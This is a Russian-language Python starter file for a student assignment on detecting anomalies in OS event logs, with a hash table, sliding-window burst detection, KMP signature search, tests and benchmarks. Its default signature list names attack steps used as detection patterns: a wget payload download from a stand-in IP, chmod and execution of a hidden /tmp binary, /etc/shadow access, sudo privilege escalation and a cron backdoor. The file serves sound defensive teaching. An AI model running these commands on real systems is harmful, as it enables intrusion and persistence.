#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра») — стартовая заготовка.

Заготовка — это каркас, а не решение: заполните все TODO самостоятельно
в соответствии с КИМ-03 и правилами использования генеративного ИИ
(docs/ai-verification.md).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — время события в секундах от начала журнала (число с плавающей
точкой), строки упорядочены по времени. Журнал и файл-ответ своего варианта:
    python ../scripts/generate_data.py --variant N --only logs

Запуск: python dz03-log-anomalies-starter.py --variant N --log <журнал.csv> --answers <ответ.csv>
"""
from __future__ import annotations

import argparse
import random
import re
import statistics
import time
from collections import Counter

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)

# Сигнатуры по умолчанию — подстроки из шагов сигнатурных последовательностей
# генератора; для вашего варианта используйте набор, выданный преподавателем.
DEFAULT_SIGNATURES = (
    "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
    "cmd=chmod +x /tmp/.cache.bin",
    "cmd=/tmp/.cache.bin",
    "path=/etc/shadow",
    "target=root method=sudo-misconfig",
    "path=/etc/cron.d/backdoor",
)

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета: полиномиальный хеш по символам частей ключа mod capacity.

        Сложность: O(L), L — суммарная длина ключа (для коротких ключей — O(1)).
        """
        parts = key if isinstance(key, tuple) else (key,)
        h = 5381
        for part in parts:
            for ch in str(part):
                h = (h * 31 + ord(ch)) & 0xFFFFFFFF
            h = (h * 131 + 7) & 0xFFFFFFFF
        return h % self.capacity

    def _rehash(self) -> None:
        old = self.buckets
        self.capacity *= 2
        self.buckets = [[] for _ in range(self.capacity)]
        for chain in old:
            for k, v in chain:
                self.buckets[self._index(k)].append((k, v))

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; рехеширование (x2) при коэффициенте заполнения > 0,75.

        Амортизированная сложность: O(1) — рехеширование O(n) происходит при
        удвоении ёмкости, т.е. раз в Θ(n) вставок.
        """
        chain = self.buckets[self._index(key)]
        for i, (k, _v) in enumerate(chain):
            if k == key:
                chain[i] = (key, value)
                return
        chain.append((key, value))
        self.size += 1
        if self.size > 0.75 * self.capacity:
            self._rehash()

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Ожидаемая сложность: O(1 + α), α ≤ 0,75."""
        for k, v in self.buckets[self._index(key)]:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        return [pair for chain in self.buckets for pair in chain]


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details». Сложность: O(размер файла)."""
    from datetime import datetime
    records: list[Record] = []
    base: datetime | None = None
    with open(path, encoding="utf-8") as f:
        for line in f:
            line = line.rstrip("\r\n")
            if not line or line.startswith("timestamp;"):
                continue  # пустая строка и заголовок (в нумерацию строк не входят)
            parts = line.split(";", 3)
            if len(parts) < 4:
                parts += [""] * (4 - len(parts))
            try:
                ts = float(parts[0])                      # число секунд
            except ValueError:
                dt = datetime.fromisoformat(parts[0])     # ISO-время генератора
                if base is None:
                    base = dt
                ts = (dt - base).total_seconds()          # секунды от начала журнала
            records.append((ts, parts[1], parts[2], parts[3]))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты по ключу (process, event_type) на собственной HashTable.

    Сложность: O(n) амортизированно (n операций get+put по O(1) каждая).
    """
    table = HashTable()
    for (_t, proc, ev, _d) in records:
        key = (proc, ev)
        table.put(key, table.get(key, 0) + 1)
    return table


def burst_windows(records: list[Record], event_type: str,
                  window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Всплески: окна [t; t + window) с числом событий типа event_type > threshold.

    Метод двух указателей: левый указатель i — начало окна, правый j только
    растёт (времена отсортированы). Сложность: O(n) на фильтрацию + O(k) на
    проход, где k — число событий типа (каждый указатель делает ≤ k шагов);
    наивный эталон — O(k^2).
    """
    times = [t for (t, _p, e, _d) in records if e == event_type]
    k = len(times)
    result: list[tuple[float, float, int]] = []
    j = 0
    for i in range(k):
        t0 = times[i]
        if j < i:
            j = i
        end = t0 + window
        while j < k and times[j] < end:
            j += 1
        cnt = j - i
        if cnt > threshold:
            result.append((t0, end, cnt))
    return result


def burst_lines(records: list[Record], event_type: str,
                windows: list[tuple[float, float, int]]) -> set[int]:
    """Номера строк событий типа event_type, попавших в найденные окна. O(n + w log n)."""
    from bisect import bisect_left
    idx = [i for i, r in enumerate(records) if r[2] == event_type]
    times = [records[i][0] for i in idx]
    lines: set[int] = set()
    for (t0, t1, _c) in windows:
        lo, hi = bisect_left(times, t0), bisect_left(times, t1)
        lines.update(idx[lo:hi])
    return lines


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text (с перекрытиями), алгоритм Кнута–Морриса–Пратта.

    Обоснование выбора: сигнатуры короткие, текст details — естественный
    (латиница, цифры, пробелы; алфавит ~60–100 символов), возможны
    повторяющиеся префиксы/перекрытия; КМП гарантирует O(n + m) в худшем
    случае без зависимости от алфавита и без доп. памяти O(|алфавит|), а
    сдвиги Бойера–Мура на коротких шаблонах (m ~ 5–15) малы. Память O(m).
    """
    m = len(pattern)
    if m == 0 or m > len(text):
        return []
    pi = [0] * m  # префикс-функция
    k = 0
    for i in range(1, m):
        while k and pattern[i] != pattern[k]:
            k = pi[k - 1]
        if pattern[i] == pattern[k]:
            k += 1
        pi[i] = k
    res: list[int] = []
    k = 0
    for i, ch in enumerate(text):
        while k and ch != pattern[k]:
            k = pi[k - 1]
        if ch == pattern[k]:
            k += 1
        if k == m:
            res.append(i - m + 1)
            k = pi[k - 1]  # продолжаем с учётом перекрытий
    return res


def find_signatures(records: list[Record],
                    signatures: list[str]) -> list[tuple[int, str, int]]:
    """Вхождения сигнатур в details: (номер строки с 0, сигнатура, позиция).

    Сложность: O(sum_i (|details_i| * s + sum |sig|)) = O(N*s) для суммарной
    длины текста N и s сигнатур.
    """
    result: list[tuple[int, str, int]] = []
    for ln, (_t, _p, _e, details) in enumerate(records):
        for sig in signatures:
            for pos in find_all(details, sig):
                result.append((ln, sig, pos))
    return result


def load_answer_positions(path: str) -> set[int]:
    """Файл-ответ logs_answers.json: номера строк данных (с 0, без заголовка).

    Всплески: start_index..end_index включительно; сигнатуры: список indices.
    """
    import json
    with open(path, encoding="utf-8") as f:
        data = json.load(f)
    lines: set[int] = set()
    for b in data.get("bursts", []):
        lines.update(range(b["start_index"], b["end_index"] + 1))
    for s in data.get("signatures", []):
        lines.update(s["indices"])
    return lines


def detector_metrics(found_lines: set[int],
                     answer_lines: set[int]) -> tuple[float, float]:
    """precision = TP/(TP+FP), recall = TP/(TP+FN); пустые множества -> 0.0."""
    tp = len(found_lines & answer_lines)
    precision = tp / len(found_lines) if found_lines else 0.0
    recall = tp / len(answer_lines) if answer_lines else 0.0
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(records: list[Record], event_type: str,
                         window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    # --- хеш-таблица: граничные случаи и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None      # отсутствующий ключ
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)                  # обновление, а не дубль
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1
    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):                              # сверка с эталоном dict
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- частоты: пустой журнал и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # --- скользящее окно: граничные случаи и сверка с наивным эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]      # всплеск
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]  # редкие
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []             # не всплеск

    # --- поиск сигнатур: перекрытия, отсутствие вхождений, сверка с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # --- метрики детектора: типовой случай и пустые множества ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)  # детектор ничего не нашёл
    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(records: list[Record], event_type: str = "AUTH_FAIL",
                   threshold: int = 5, signatures: list[str] | None = None) -> None:
    """Замеры этапов на префиксах журнала; выводит время и отношение к предыдущему размеру."""
    signatures = signatures or ["segfault"]
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    if len(sizes) < 3 and records:
        sizes = sorted({max(1, len(records) // 9), max(1, len(records) // 3), len(records)})
    prev: dict[str, float] = {}
    prev_n = 0
    for n in sizes:
        prefix = records[:n]
        row = {
            "частоты": bench(event_frequencies, prefix),
            "окно": bench(burst_windows, prefix, event_type, WINDOW, threshold),
            "сигнатуры": bench(find_signatures, prefix, signatures),
        }
        print(f"\nn={n}:")
        for name, t in row.items():
            ratio = f"  (x{t / prev[name]:.2f} при росте n в x{n / prev_n:.2f})" if prev else ""
            print(f"  {name:10s} t={t:.6f} c{ratio}")
        prev, prev_n = row, n
    print("\nОжидание: все три этапа линейны по n, т.е. отношение времени ~ отношению размеров.")


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    ap.add_argument("--event-type", nargs="+", default=["login", "net_conn", "exec"],
                    help="контролируемые типы событий (по варианту; можно несколько)")
    ap.add_argument("--threshold", type=int, default=10, help="порог всплеска (по варианту)")
    ap.add_argument("--signatures", nargs="+", default=list(DEFAULT_SIGNATURES),
                    help="сигнатуры (по варианту); с пробелами — в кавычках")
    args = ap.parse_args()
    seed = 30 + args.variant  # единый seed варианта (docs/reproducibility.md)
    random.seed(seed)
    self_check()
    if not args.log:
        return
    records = parse_log(args.log)
    print(f"Записей в журнале: {len(records)}")

    freq = event_frequencies(records)
    ref = Counter((p, e) for (_t, p, e, _d) in records)
    assert sorted(freq.items()) == sorted(ref.items()), "частоты расходятся с Counter"
    print(f"Частоты: {len(freq.items())} пар (process, event_type), сверка с Counter: OK")

    b_lines: set[int] = set()
    for et in args.event_type:
        windows = burst_windows(records, et, WINDOW, args.threshold)
        lines_et = burst_lines(records, et, windows)
        b_lines |= lines_et
        print(f"Тип {et}: всплесковых окон {len(windows)}, строк в них {len(lines_et)}")

    sigs = find_signatures(records, args.signatures)
    s_lines = {ln for (ln, _s, _p) in sigs}
    print(f"Вхождений сигнатур: {len(sigs)}, строк: {len(s_lines)}")

    found = b_lines | s_lines
    print(f"Всего строк-кандидатов в аномалии: {len(found)}")
    run_benchmarks(records, args.event_type[0], args.threshold, args.signatures)

    if args.answers:
        answer = load_answer_positions(args.answers)
        p, r = detector_metrics(found, answer)
        print(f"\nВерификация: precision={p:.3f}, recall={r:.3f} "
              f"(TP={len(found & answer)}, FP={len(found - answer)}, FN={len(answer - found)})")


if __name__ == "__main__":
    main()